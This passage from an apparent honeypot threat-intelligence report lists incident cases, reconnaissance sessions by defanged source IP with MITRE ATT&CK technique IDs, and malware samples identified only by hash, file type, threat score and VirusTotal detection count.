| IR-5f253070e621 | HIGH | `92.118.39[.]71` | 2026-12-16 10:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2482856d021d | HIGH | `92.118.39[.]71` | 2026-12-16 10:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9ab91d152fd4 | HIGH | `58.220.39[.]200` | 2026-12-16 10:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d2fd680fd4be | HIGH | `92.118.39[.]71` | 2026-12-16 10:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ba5ad7af8a22 | HIGH | `92.118.39[.]71` | 2026-12-16 10:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5e8e5892350f | HIGH | `92.118.39[.]71` | 2026-12-16 10:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ecc98621f90 | HIGH | `92.118.39[.]71` | 2026-12-16 10:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-85e91dd87b3e | HIGH | `92.118.39[.]71` | 2026-12-16 10:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d8614c30b83e | HIGH | `92.118.39[.]71` | 2026-12-16 10:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-86c42f52b8b7 | HIGH | `92.118.39[.]71` | 2026-12-16 10:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ea1fbcfdaa7f | HIGH | `92.118.39[.]71` | 2026-12-16 10:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-73b96e341e7f | HIGH | `92.118.39[.]71` | 2026-12-16 10:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-79c8dd1dc0d1 | HIGH | `92.118.39[.]71` | 2026-12-16 10:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c33ebb03ae2e | HIGH | `144.22.238[.]238` | 2026-12-16 10:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-56284b618b52 | HIGH | `92.118.39[.]71` | 2026-12-16 10:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4a0ab6438f4d | HIGH | `92.118.39[.]71` | 2026-12-16 10:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-134147bde00a | HIGH | `92.118.39[.]71` | 2026-12-16 10:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c8f47f1c415a | HIGH | `92.118.39[.]71` | 2026-12-16 11:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-716a7b358e19 | HIGH | `92.118.39[.]71` | 2026-12-16 11:02 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e70c99d01504 | HIGH | `179.131.8[.]15` | 2026-12-16 11:03 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-5e8e1d977307 | HIGH | `92.118.39[.]71` | 2026-12-16 11:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-80dbba614337 | HIGH | `92.118.39[.]71` | 2026-12-16 11:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fb7649a3c093 | HIGH | `154.57.216[.]142` | 2026-12-16 11:07 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-bb404da2eed6 | HIGH | `92.118.39[.]71` | 2026-12-16 11:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-04879e784920 | HIGH | `92.118.39[.]71` | 2026-12-16 11:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-85f7ac112147 | HIGH | `92.118.39[.]71` | 2026-12-16 11:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-36849ea37a35 | HIGH | `92.118.39[.]71` | 2026-12-16 11:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0c9c6edc8602 | HIGH | `92.118.39[.]71` | 2026-12-16 11:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5e9b5b173d0c | HIGH | `92.118.39[.]71` | 2026-12-16 11:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-08a2de83fc49 | HIGH | `101.96.229[.]2` | 2026-12-16 11:18 | Y | 24 | 0 | `T1078 · T1083 · T1592` |
| IR-85f9deb32412 | HIGH | `92.118.39[.]71` | 2026-12-16 11:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-25819a80e03f | HIGH | `92.118.39[.]71` | 2026-12-16 11:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6637a283ba04 | HIGH | `92.118.39[.]71` | 2026-12-16 11:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eca04f2defab | HIGH | `207.148.134[.]251` | 2026-12-16 11:25 | Y | 1 | 0 | `T1078 · T1592` |
| IR-0b54e8bf75b8 | HIGH | `92.118.39[.]71` | 2026-12-16 11:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1fa757e4e1f5 | HIGH | `179.62.216[.]38` | 2026-12-16 11:27 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-913832cf0a1d | HIGH | `92.118.39[.]71` | 2026-12-16 11:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fae8f0ac5bdc | HIGH | `92.118.39[.]71` | 2026-12-16 11:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-084651ca8e5a | HIGH | `92.118.39[.]71` | 2026-12-16 11:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9680a8517cfc | HIGH | `92.118.39[.]71` | 2026-12-16 11:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fdfe9d79adb9 | HIGH | `92.118.39[.]71` | 2026-12-16 11:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0c8fb1a4a051 | HIGH | `92.118.39[.]71` | 2026-12-16 11:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d6e2a94dac35 | HIGH | `92.118.39[.]71` | 2026-12-16 11:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7f45cb109be0 | HIGH | `92.118.39[.]71` | 2026-12-16 11:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-26fed1da8d90 | HIGH | `92.118.39[.]71` | 2026-12-16 11:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-50347ccf2cd4 | HIGH | `92.118.39[.]71` | 2026-12-16 11:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-05c27df8c35c | HIGH | `92.118.39[.]71` | 2026-12-16 11:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bf9e02965509 | HIGH | `92.118.39[.]71` | 2026-12-16 11:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b581a033977d | HIGH | `92.118.39[.]71` | 2026-12-16 11:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f4e7f6e52352 | HIGH | `92.118.39[.]71` | 2026-12-16 11:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-625e5b58474e | HIGH | `92.118.39[.]71` | 2026-12-16 11:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f3ff0af7e990 | HIGH | `92.118.39[.]71` | 2026-12-16 11:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f424171ada4d | HIGH | `92.118.39[.]71` | 2026-12-16 11:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-114db9a91821 | HIGH | `92.118.39[.]71` | 2026-12-16 11:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8378f6eba9d4 | HIGH | `152.32.207[.]150` | 2026-12-16 11:57 | Y | 0 | 0 | `T1078` |
_… 187 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `193.47.62[.]149` | **3** | 2026-12-16 05:05 | 2026-12-16 08:51 | 0m | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | **2** | 2026-12-16 11:22 | 2026-12-16 12:52 | 2m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-16 05:29 | 2026-12-16 06:05 | 3m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-16 09:40 | 2026-12-16 10:11 | 2m | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]227` | **2** | 2026-12-16 15:53 | 2026-12-16 16:33 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]26` | **2** | 2026-12-16 09:06 | 2026-12-16 10:29 | 0m | 0 | `T1592` | 🟢 LOW |
| `71.6.134[.]230` | **2** | 2026-12-16 13:48 | 2026-12-16 14:04 | 0m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | **2** | 2026-12-16 16:34 | 2026-12-16 18:33 | 0m | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]71` | **2** | 2026-12-16 09:57 | 2026-12-16 10:17 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `101.96.229[.]2` | 1 | 2026-12-16 12:28 | 2026-12-16 12:30 | 120s | 0 | `T1592` | 🟢 LOW |
| `118.145.182[.]105` | 1 | 2026-12-16 07:56 | 2026-12-16 07:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `118.26.110[.]171` | 1 | 2026-12-16 07:04 | 2026-12-16 07:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `138.204.84[.]140` | 1 | 2026-12-16 17:20 | 2026-12-16 17:21 | 14s | 0 | `T1592` | 🟢 LOW |
| `143.110.182[.]33` | 1 | 2026-12-16 11:41 | 2026-12-16 11:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `146.190.121[.]26` | 1 | 2026-12-16 17:55 | 2026-12-16 17:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `147.182.141[.]132` | 1 | 2026-12-16 14:18 | 2026-12-16 14:19 | 59s | 0 | `T1592` | 🟢 LOW |
| `152.32.207[.]150` | 1 | 2026-12-16 11:57 | 2026-12-16 11:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `159.65.135[.]131` | 1 | 2026-12-16 10:28 | 2026-12-16 10:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-16 17:33 | 2026-12-16 17:34 | 29s | 0 | `T1592` | 🟢 LOW |
| `167.249.27[.]228` | 1 | 2026-12-16 08:00 | 2026-12-16 08:00 | 13s | 0 | `T1592` | 🟢 LOW |
| `167.71.8[.]90` | 1 | 2026-12-16 11:15 | 2026-12-16 11:15 | 30s | 0 | `T1592` | 🟢 LOW |
| `172.236.239[.]55` | 1 | 2026-12-16 05:30 | 2026-12-16 05:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `174.138.49[.]97` | 1 | 2026-12-16 11:34 | 2026-12-16 11:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `176.121.13[.]219` | 1 | 2026-12-16 05:37 | 2026-12-16 05:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `178.217.76[.]1` | 1 | 2026-12-16 18:40 | 2026-12-16 18:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `178.217.76[.]4` | 1 | 2026-12-16 18:40 | 2026-12-16 18:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `178.217.76[.]6` | 1 | 2026-12-16 18:40 | 2026-12-16 18:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.97.19[.]171` | 1 | 2026-12-16 15:11 | 2026-12-16 15:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `180.151.90[.]46` | 1 | 2026-12-16 07:56 | 2026-12-16 07:56 | 4s | 0 | `T1592` | 🟢 LOW |
| `182.77.72[.]198` | 1 | 2026-12-16 07:56 | 2026-12-16 07:56 | 4s | 0 | `T1592` | 🟢 LOW |
| `185.191.236[.]38` | 1 | 2026-12-16 07:33 | 2026-12-16 07:33 | 6s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]10` | 1 | 2026-12-16 17:30 | 2026-12-16 17:31 | 4s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]7` | 1 | 2026-12-16 17:31 | 2026-12-16 17:31 | 5s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]8` | 1 | 2026-12-16 17:31 | 2026-12-16 17:31 | 8s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]9` | 1 | 2026-12-16 17:31 | 2026-12-16 17:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.158.236[.]74` | 1 | 2026-12-16 11:35 | 2026-12-16 11:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-16 12:14 | 2026-12-16 12:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-16 14:21 | 2026-12-16 14:23 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-16 16:49 | 2026-12-16 16:49 | 9s | 0 | `T1592` | 🟢 LOW |
| `192.155.85[.]254` | 1 | 2026-12-16 14:22 | 2026-12-16 14:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | 1 | 2026-12-16 05:11 | 2026-12-16 05:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | 1 | 2026-12-16 07:53 | 2026-12-16 07:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | 1 | 2026-12-16 12:29 | 2026-12-16 12:29 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `193.47.62[.]152` | 1 | 2026-12-16 05:54 | 2026-12-16 05:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]153` | 1 | 2026-12-16 12:07 | 2026-12-16 12:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]26` | 1 | 2026-12-16 05:04 | 2026-12-16 05:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]177` | 1 | 2026-12-16 18:29 | 2026-12-16 18:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]192` | 1 | 2026-12-16 14:39 | 2026-12-16 14:39 | 1s | 0 | `T1592` | 🟢 LOW |
| `196.251.102[.]78` | 1 | 2026-12-16 15:50 | 2026-12-16 15:50 | 2s | 1 | `T1110.001` | 🟢 LOW |
| `199.165.159[.]97` | 1 | 2026-12-16 06:49 | 2026-12-16 06:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `2.57.122[.]150` | 1 | 2026-12-16 17:28 | 2026-12-16 17:28 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `20.194.27[.]227` | 1 | 2026-12-16 17:58 | 2026-12-16 17:58 | 6s | 0 | `T1592` | 🟢 LOW |
| `20.65.179[.]65` | 1 | 2026-12-16 10:26 | 2026-12-16 10:26 | 10s | 0 | `T1592` | 🟢 LOW |
| `20.83.154[.]110` | 1 | 2026-12-16 11:10 | 2026-12-16 11:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `207.148.134[.]251` | 1 | 2026-12-16 11:25 | 2026-12-16 11:25 | 4s | 0 | `T1592` | 🟢 LOW |
| `209.99.190[.]215` | 1 | 2026-12-16 05:15 | 2026-12-16 05:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.230.93[.]1` | 1 | 2026-12-16 09:22 | 2026-12-16 09:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.76[.]130` | 1 | 2026-12-16 10:34 | 2026-12-16 10:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.76[.]30` | 1 | 2026-12-16 08:14 | 2026-12-16 08:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.78[.]133` | 1 | 2026-12-16 10:34 | 2026-12-16 10:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `23.95.191[.]219` | 1 | 2026-12-16 06:10 | 2026-12-16 06:10 | 3s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `24.152.59[.]34` | 1 | 2026-12-16 13:49 | 2026-12-16 13:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `24.156.28[.]238` | 1 | 2026-12-16 17:31 | 2026-12-16 17:31 | 14s | 0 | `T1592` | 🟢 LOW |
| `35.210.11[.]17` | 1 | 2026-12-16 05:13 | 2026-12-16 05:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.49[.]82` | 1 | 2026-12-16 05:05 | 2026-12-16 05:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `4.148.240[.]176` | 1 | 2026-12-16 17:35 | 2026-12-16 17:35 | 9s | 0 | `T1592` | 🟢 LOW |
| `40.124.117[.]31` | 1 | 2026-12-16 16:48 | 2026-12-16 16:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `42.51.33[.]22` | 1 | 2026-12-16 07:56 | 2026-12-16 07:56 | 3s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-16 08:38 | 2026-12-16 08:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-16 13:37 | 2026-12-16 13:37 | 1s | 0 | `T1592` | 🟢 LOW |
| `5.77.204[.]211` | 1 | 2026-12-16 11:51 | 2026-12-16 11:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `54.210.20[.]214` | 1 | 2026-12-16 10:41 | 2026-12-16 10:41 | 2s | 0 | `T1592` | 🟢 LOW |
| `62.133.46[.]7` | 1 | 2026-12-16 07:26 | 2026-12-16 07:26 | 5s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]232` | 1 | 2026-12-16 09:24 | 2026-12-16 09:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]125` | 1 | 2026-12-16 17:52 | 2026-12-16 17:52 | 18s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]139` | 1 | 2026-12-16 17:52 | 2026-12-16 17:52 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]212` | 1 | 2026-12-16 16:46 | 2026-12-16 16:46 | 8s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]223` | 1 | 2026-12-16 17:53 | 2026-12-16 17:53 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]99` | 1 | 2026-12-16 17:48 | 2026-12-16 17:49 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]181` | 1 | 2026-12-16 17:38 | 2026-12-16 17:38 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]105` | 1 | 2026-12-16 17:48 | 2026-12-16 17:48 | 16s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]184` | 1 | 2026-12-16 16:49 | 2026-12-16 16:49 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]196` | 1 | 2026-12-16 16:47 | 2026-12-16 16:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]69` | 1 | 2026-12-16 17:51 | 2026-12-16 17:51 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]77` | 1 | 2026-12-16 05:01 | 2026-12-16 05:01 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]78` | 1 | 2026-12-16 14:48 | 2026-12-16 14:48 | 6s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]94` | 1 | 2026-12-16 17:49 | 2026-12-16 17:50 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]90` | 1 | 2026-12-16 17:53 | 2026-12-16 17:53 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.228.53[.]136` | 1 | 2026-12-16 16:21 | 2026-12-16 16:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.228.53[.]46` | 1 | 2026-12-16 10:25 | 2026-12-16 10:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `68.183.25[.]242` | 1 | 2026-12-16 14:24 | 2026-12-16 14:24 | 1s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-16 14:24 | 2026-12-16 14:26 | 120s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-16 06:33 | 2026-12-16 06:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-16 10:12 | 2026-12-16 10:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-16 13:43 | 2026-12-16 13:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-16 17:49 | 2026-12-16 17:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]246` | 1 | 2026-12-16 04:55 | 2026-12-16 04:55 | 2s | 0 | `T1592` | 🟢 LOW |
| `77.67.26[.]83` | 1 | 2026-12-16 14:06 | 2026-12-16 14:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.27.162[.]44` | 1 | 2026-12-16 06:44 | 2026-12-16 06:44 | 11s | 0 | `T1592` | 🟢 LOW |
| `8.134.239[.]76` | 1 | 2026-12-16 09:01 | 2026-12-16 09:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `8.216.5[.]102` | 1 | 2026-12-16 05:35 | 2026-12-16 05:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-16 05:28 | 2026-12-16 05:28 | 10s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-16 18:54 | 2026-12-16 18:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]33` | 1 | 2026-12-16 06:41 | 2026-12-16 06:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]45` | 1 | 2026-12-16 16:57 | 2026-12-16 16:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `86.100.207[.]16` | 1 | 2026-12-16 16:37 | 2026-12-16 16:38 | 24s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-16 08:35 | 2026-12-16 08:35 | 9s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-16 13:33 | 2026-12-16 13:33 | 7s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]75` | 1 | 2026-12-16 13:35 | 2026-12-16 13:35 | 9s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `94.168.120[.]202` | 1 | 2026-12-16 11:47 | 2026-12-16 11:47 | 10s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
